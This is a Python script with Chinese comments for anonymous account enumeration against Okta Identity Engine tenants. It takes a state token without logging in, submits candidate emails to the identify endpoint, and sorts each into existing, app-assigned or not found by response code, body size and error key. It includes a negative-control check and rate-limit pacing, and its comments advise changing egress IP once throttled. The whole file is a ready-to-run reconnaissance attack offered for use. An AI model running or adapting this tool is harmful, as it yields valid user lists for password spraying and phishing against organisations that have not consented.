#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Okta Identity Engine (IDX) — /idp/idx/identify 无口令账号存在性枚举

判据（三者必须同时对上）:
  不存在        : HTTP 401, body ≈10539B, remediation 仍为 identify 表单
  存在/未分配app: HTTP 200, body ≈1490B, messages[].i18n.key = idx.error.code.user_not_assigned
  存在/已分配app: HTTP 200, remediation 变为 challenge-authenticator / select-authenticator

前置: 租户为 IDX pipeline（/idp/idx/* 存在）; 能匿名从 authorize 页取 stateToken。
不需要任何账号、口令、验证码。同一 stateHandle 可连续换 identifier 复用。

用法:
  python okta_idx_identify_enum.py -t https://<TENANT>.okta.com \
      -c <CLIENT_ID> -r https://<ADMIN_APP>.okta.com/admin/sso/callback \
      -f candidates.txt --delay 5
"""

import argparse
import base64
import hashlib
import json
import re
import secrets
import sys
import time

import requests
import urllib3
from requests.utils import quote

urllib3.disable_warnings()


UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36")


def b64url(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).decode().rstrip("=")


def make_pkce():
    verifier = b64url(secrets.token_bytes(32))
    challenge = b64url(hashlib.sha256(verifier.encode()).digest())
    return verifier, challenge


def new_session():
    s = requests.Session()
    # 本机有 TUN/fake-IP/全局代理时按需改成 False
    s.trust_env = True
    s.verify = False
    s.headers.update({"User-Agent": UA})
    return s


def get_state_token(s, tenant, client_id, redirect_uri):
    """GET /oauth2/v1/authorize 并从前端 HTML 里取出 var stateToken = '...'"""
    verifier, challenge = make_pkce()
    url = tenant.rstrip("/") + "/oauth2/v1/authorize"
    params = {
        "response_type": "code",
        "client_id": client_id,
        "redirect_uri": redirect_uri,
        "scope": "openid",
        "state": secrets.token_hex(16),
        "nonce": secrets.token_hex(14),
        "code_challenge": challenge,
        "code_challenge_method": "S256",
    }
    r = s.get(url, params=params, allow_redirects=False, timeout=30)
    # code_challenge 非法时这里会是 302，而不是 200 的登录页
    if r.status_code != 200:
        raise RuntimeError("authorize 未返回登录页: %s len=%d loc=%s"
                           % (r.status_code, len(r.content),
                              r.headers.get("Location")))
    m = re.search(r"var\s+stateToken\s*=\s*'([^']+)'", r.text)
    if not m:
        raise RuntimeError("登录页未找到 stateToken（可能非 IDX pipeline 或客户端不同）")
    return m.group(1)


def introspect(s, tenant, state_token):
    """匿名 stateToken -> stateHandle + identify remediation"""
    url = tenant.rstrip("/") + "/idp/idx/introspect"
    r = s.post(url, json={"stateToken": state_token},
               headers={"Accept": "application/json; okta-version=1.0.0",
                        "Content-Type": "application/json"}, timeout=30)
    if r.status_code != 200:
        raise RuntimeError("introspect 失败: %s len=%d" % (r.status_code, len(r.content)))
    j = r.json()
    sh = j.get("stateHandle")
    if not sh:
        raise RuntimeError("introspect 响应无 stateHandle: %s" % r.text[:300])
    return sh, r


def identify(s, tenant, state_handle, identifier):
    url = tenant.rstrip("/") + "/idp/idx/identify"
    body = {"stateHandle": state_handle, "identifier": identifier, "rememberMe": False}
    r = s.post(url, json=body,
               headers={"Accept": "application/json; okta-version=1.0.0",
                        "Content-Type": "application/json"}, timeout=30)
    return r


def classify(r):
    """返回 (verdict, detail)"""
    n = len(r.content)
    if r.status_code == 429:
        return "THROTTLED", "429/%dB" % n
    try:
        j = r.json()
    except Exception:
        return "UNKNOWN", "%d/%dB non-json" % (r.status_code, n)

    keys = []
    try:
        for msg in j.get("messages", {}).get("value", []) or []:
            k = (msg.get("i18n") or {}).get("key")
            if k:
                keys.append(k)
    except Exception:
        pass

    if "idx.error.code.user_not_assigned" in keys:
        return "EXISTS", "200/%dB user_not_assigned" % n

    # 存在且已分配该应用：remediation 会离开 identify 表单
    rem = j.get("remediation") or []
    names = [x.get("name") for x in rem if isinstance(x, dict)]
    if r.status_code == 200 and names and "identify" not in names:
        return "ASSIGNED", "200/%dB remediation=%s" % (n, ",".join(map(str, names)))

    if r.status_code == 401:
        # 负控基线：仍在 identify 表单，可重填
        return "NOT_FOUND", "401/%dB identify-form" % n

    return "UNKNOWN", "%d/%dB keys=%s" % (r.status_code, n, ",".join(keys))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-t", "--tenant", required=True, help="https://<TENANT>.okta.com")
    ap.add_argument("-c", "--client-id", required=True, help="公开 client_id（前端/登录跳转可取）")
    ap.add_argument("-r", "--redirect-uri", required=True, help="必须与注册值逐字符一致")
    ap.add_argument("-f", "--file", required=True, help="每行一个邮箱/用户名")
    ap.add_argument("--delay", type=float, default=5.0, help="每发间隔秒，默认 5")
    ap.add_argument("--state-token", help="复用已有 stateToken，跳过 authorize")
    args = ap.parse_args()

    ids = [x.strip() for x in open(args.file, encoding="utf-8", errors="ignore")
           if x.strip() and not x.startswith("#")]
    if not ids:
        sys.exit("候选文件为空")

    s = new_session()
    st = args.state_token or get_state_token(s, args.tenant, args.client_id, args.redirect_uri)
    sh, _ = introspect(s, args.tenant, st)
    print("[*] stateHandle=%s…  candidates=%d" % (sh[:24], len(ids)), file=sys.stderr)

    # 先负控：必须得到 NOT_FOUND，否则说明通道/判据不对
    neg = "atx-nonexist-%s@example.com" % secrets.token_hex(4)
    v, d = classify(identify(s, args.tenant, sh, neg))
    print("[*] negative-control %s -> %s (%s)" % (neg, v, d), file=sys.stderr)
    if v != "NOT_FOUND":
        print("[!] 负控不成立，停止（判据不适用或状态已变化）", file=sys.stderr)
        sys.exit(2)

    for i, ident in enumerate(ids):
        if i:
            time.sleep(args.delay)
        r = identify(s, args.tenant, sh, ident)
        verdict, detail = classify(r)
        # 有些租户会在响应里轮换 stateHandle，能取到就更新
        try:
            nsh = r.json().get("stateHandle")
            if nsh:
                sh = nsh
        except Exception:
            pass
        print("%s\t%s\t%s" % (ident, verdict, detail), flush=True)
        if verdict == "THROTTLED":
            print("[!] 触发限流，建议停止并换出口/拉长间隔", file=sys.stderr)
            break


if __name__ == "__main__":
    main()